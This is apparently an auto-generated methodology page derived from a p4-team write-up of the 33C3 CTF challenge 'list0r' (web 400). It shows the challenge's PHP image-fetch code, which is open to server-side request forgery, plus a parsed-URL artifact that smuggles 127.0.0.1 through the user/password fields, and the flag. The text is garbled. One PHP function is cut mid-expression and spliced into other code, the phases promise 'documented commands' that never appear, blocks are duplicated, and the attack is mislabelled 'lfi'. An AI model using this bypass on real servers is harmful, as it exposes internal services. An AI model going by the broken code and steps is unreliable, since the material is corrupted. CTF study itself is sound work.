# list0r (web 400)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DD8097C49648C4D7`
> Repository: p4-team/ctf
> Original path: 2016-12-27-33c3/web_400_list0r/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2016-12-27-33c3/web_400_list0r/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `lfi`
**Platform:** 2016 12 27 33 C 3
**Difficulty:** 

## Description

Public 2016 12 27 33 c 3 write-up for list0r (web 400).

## Concept

Public 2016 12 27 33 c 3 write-up for list0r (web 400).

## Objective

Reproduce the documented solution for list0r (web 400) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

curl, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```php
if (isset($_POST["pic"]) && $_POST["pic"] != "" && !is_admin()) {
	$pic = get_contents($_POST["pic"]);
	if (!is_image($pic)) {
		die("Does this look like an image to you???????? people are dumb these days..." . htmlspecialchars($pic));
	} else {
		$pic_name = "profiles/" . sha1(rand());
		file_put_contents($pic_name, $pic);
	}
}
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```php
function in_cidr($cidr, $ip) {
	list($prefix, $mask) = explode("/", $cidr);

	return 0 === (((ip2long($ip) ^ ip2long($prefix)) >> $mask) There was no host in your url!");
		}

		$host = $url_parts["host"];

		if (filter_var($host, FILTER_VALIDATE_IP, FILTER_FLAG_IPV4)) {
			$ip = $host;
		} else {
			$ip = dns_get_record($host, DNS_A);
			if (count($ip) > 0) {
				$ip = $ip[0]["ip"];
				debug("Resolved to {$ip}");
			} else {
				die("Your host couldn't be resolved man...");
			}
		}

		foreach ($disallowed_cidrs as $cidr) {
			if (in_cidr($cidr, $ip)) {
				die("That IP is a blacklisted cidr ({$cidr})!");
			}
		}

		// all good, curl now
		debug("Curling {$url}");
		$curl = curl_init();
		curl_setopt($curl, CURLOPT_URL, $url);
		curl_setopt($curl, CURLOPT_RETURNTRANSFER, true);
		curl_setopt($curl, CURLOPT_SSL_VERIFYPEER, false);
		curl_setopt($curl, CURLOPT_MAXREDIRS, 0);
		curl_setopt($curl, CURLOPT_TIMEOUT, 3);
		curl_setopt($curl, CURLOPT_PROTOCOLS, CURLPROTO_ALL 
			& ~CURLPROTO_FILE 
			& ~CURLPROTO_SCP); // no files plzzz
		curl_setopt($curl, CURLOPT_RESOLVE, array($host.":".$ip)); // no dns rebinding plzzz

		$data = curl_exec($curl);

		if (!$data) {
			die("something went wrong....");
		}

		if (curl_error($curl) && strpos(curl_error($curl), "timed out")) {
			die("Timeout!! thats a slowass  server");
		}

		// check for redirects
		$status = curl_getinfo($curl, CURLINFO_HTTP_CODE);
		if ($status >= 301 and $status <= 308) {
			$url = curl_getinfo($curl, CURLINFO_REDIRECT_URL);
		} else {
			return $data;
		}

	} while (1);
}
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
array (
  'scheme' => 'http',
  'host' => '33c3ctf.ccc.ac',
  'user' => 'what',
  'pass' => 'ever@127.0.0.1:80',
  'path' => '/reeeaally/reallyy/c00l/and_aw3sme_flag',
)

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** Does this look like an image to you???????? people are dumb these days...

33C3_w0w_is_th3r3_anything_that_php_actually_gets_right?!???

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```php
if (isset($_POST["pic"]) && $_POST["pic"] != "" && !is_admin()) {
	$pic = get_contents($_POST["pic"]);
	if (!is_image($pic)) {
		die("Does this look like an image to you???????? people are dumb these days..." . htmlspecialchars($pic));
	} else {
		$pic_name = "profiles/" . sha1(rand());
		file_put_contents($pic_name, $pic);
	}
}
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```php
function in_cidr($cidr, $ip) {
	list($prefix, $mask) = explode("/", $cidr);

	return 0 === (((ip2long($ip) ^ ip2long($prefix)) >> $mask) There was no host in your url!");
		}

		$host = $url_parts["host"];

		if (filter_var($host, FILTER_VALIDATE_IP, FILTER_FLAG_IPV4)) {
			$ip = $host;
		} else {
			$ip = dns_get_record($host, DNS_A);
			if (count($ip) > 0) {
				$ip = $ip[0]["ip"];
				debug("Resolved to {$ip}");
			} else {
				die("Your host couldn't be resolved man...");
			}
		}

		foreach ($disallowed_cidrs as $cidr) {
			if (in_cidr($cidr, $ip)) {
				die("That IP is a blacklisted cidr ({$cidr})!");
			}
		}

		// all good, curl now
		debug("Curling {$url}");
		$curl = curl_init();
		curl_setopt($curl, CURLOPT_URL, $url);
		curl_setopt($curl, CURLOPT_RETURNTRANSFER, true);
		curl_setopt($curl, CURLOPT_SSL_VERIFYPEER, false);
		curl_setopt($curl, CURLOPT_MAXREDIRS, 0);
		curl_setopt($curl, CURLOPT_TIMEOUT, 3);
		curl_setopt($curl, CURLOPT_PROTOCOLS, CURLPROTO_ALL 
			& ~CURLPROTO_FILE 
			& ~CURLPROTO_SCP); // no files plzzz
		curl_setopt($curl, CURLOPT_RESOLVE, array($host.":".$ip)); // no dns rebinding plzzz

		$data = curl_exec($curl);

		if (!$data) {
			die("something went wrong....");
		}

		if (curl_error($curl) && strpos(curl_error($curl), "timed out")) {
			die("Timeout!! thats a slowass  server");
		}

		// check for redirects
		$status = curl_getinfo($curl, CURLINFO_HTTP_CODE);
		if ($status >= 301 and $status <= 308) {
			$url = curl_getinfo($curl, CURLINFO_REDIRECT_URL);
		} else {
			return $data;
		}

	} while (1);
}
```

## Source

- Repository: `p4-team/ctf`
- Path: `2016-12-27-33c3/web_400_list0r/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2016-12-27-33c3/web_400_list0r/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
